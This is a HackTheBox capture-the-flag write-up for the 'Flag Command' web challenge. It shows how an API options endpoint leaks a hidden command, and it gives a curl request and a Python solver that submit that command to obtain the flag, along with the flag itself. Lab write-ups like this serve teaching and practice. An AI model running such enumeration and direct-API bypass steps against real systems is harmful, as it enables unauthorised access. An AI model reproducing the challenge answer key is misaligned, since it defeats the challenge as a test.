# HTB Flag Command :  Writeup

## Challenge Information
- **Name**: Flag Command
- **Platform**: HackTheBox
- **Category**: Web / Terminal Challenge
- **Difficulty**: Very Easy
- **Target**: `154.57.164.67:33172` (HTTP)

## Description
Embark on the "Dimensional Escape Quest" where you wake up in a mysterious forest maze that's not quite of this world. Navigate singing squirrels, mischievous nymphs, and grumpy wizards in a whimsical labyrinth that may lead to otherworldly surprises. Will you conquer the enchanted maze or find yourself lost in a different dimension of magical challenges?

## Solution Overview

### The Game
The target is a terminal-based text adventure game where players navigate a forest by selecting from command options. The game is served by a Flask/Werkzeug application with a JavaScript frontend that renders a terminal interface.

### Key Discovery
By examining the JavaScript files served by the web application, I discovered the client calls two API endpoints:
- `GET /api/options` :  Returns all possible commands for each game step
- `POST /api/monitor` :  Processes a command and returns the game response

### The Vulnerability
The `/api/options` endpoint returns a JSON structure that includes a `secret` category containing a hidden command:

```json
{
  "allPossibleCommands": {
    "1": ["HEAD NORTH", "HEAD WEST", "HEAD EAST", "HEAD SOUTH"],
    "2": ["GO DEEPER INTO THE FOREST", "FOLLOW A MYSTERIOUS PATH", "CLIMB A TREE", "TURN BACK"],
    "3": ["EXPLORE A CAVE", "CROSS A RICKETY BRIDGE", "FOLLOW A GLOWING BUTTERFLY", "SET UP CAMP"],
    "4": ["ENTER A MAGICAL PORTAL", "SWIM ACROSS A MYSTERIOUS LAKE", "FOLLOW A SINGING SQUIRREL", "BUILD A RAFT AND SAIL DOWNSTREAM"],
    "secret": ["Blip-blop, in a pickle with a hiccup! Shmiggity-shmack"]
  }
}
```

### Exploit
Simply submit the secret command via the `/api/monitor` endpoint:

```bash
curl -X POST http://154.57.164.67:33172/api/monitor \
  -H "Content-Type: application/json" \
  -d '{"command": "Blip-blop, in a pickle with a hiccup! Shmiggity-shmack"}'
```

**Response:**
```json
{"message": "HTB{D3v3l0p3r_t00l5_4r3_b35t__t0015_wh4t_d0_y0u_Th1nk??}"}
```

## Python Solver

```python
#!/usr/bin/env python3
import requests

BASE_URL = "http://154.57.164.67:33172"

def solve():
    # Get all possible commands
    options = requests.get(f"{BASE_URL}/api/options").json()
    secret_cmd = options["allPossibleCommands"]["secret"][0]
    
    # Submit the secret command
    response = requests.post(
        f"{BASE_URL}/api/monitor",
        json={"command": secret_cmd}
    )
    
    message = response.json()["message"]
    print(message)
    return message

if __name__ == "__main__":
    solve()
```

### Execution
```bash
$ python3 solve.py
HTB{D3v3l0p3r_t00l5_4r3_b35t__t0015_wh4t_d0_y0u_Th1nk??}
```

## Flag
`HTB{D3v3l0p3r_t00l5_4r3_b35t__t0015_wh4t_d0_y0u_Th1nk??}`

## Technical Details

### API Endpoints
| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/api/options` | GET | Returns `allPossibleCommands` object with steps 1-4 and secret |
| `/api/monitor` | POST | Accepts `{command: string}` and returns `{message: string}` |

### Game Logic (Client-Side)
The JavaScript checks:
```javascript
if (availableOptions[currentStep].includes(currentCommand) || availableOptions['secret'].includes(currentCommand)) {
    // Process command
}
```

The server-side logic validates commands and returns appropriate responses. The secret command bypasses the normal game progression and immediately returns the flag.

### Key Insights
1. **API Enumeration**: The `/api/options` endpoint was not obvious from the UI but was referenced in the JavaScript
2. **Information Disclosure**: The options endpoint reveals all possible commands, including hidden ones
3. **Direct API Access**: The game can be solved by bypassing the UI and calling APIs directly
4. **Hidden Secret**: The "secret" command is a catch-all that returns the flag

## Common Pitfalls

| Pitfall | Solution |
|---------|----------|
| Missing /api/options | Check JavaScript for API endpoint references |
| Wrong command format | Use exact string from API response |
| Missing Content-Type header | Must be application/json for POST |
| Timeout | The server responds quickly; adjust socket timeout |

## Lessons Learned
1. Always examine all JavaScript files for API endpoint references
2. API endpoints may expose more data than intended
3. Game logic can often be bypassed by calling backend APIs directly
4. Hidden/secret features are often discoverable through API enumeration

## Flag
`HTB{D3v3l0p3r_t00l5_4r3_b35t__t0015_wh4t_d0_y0u_Th1nk??}`
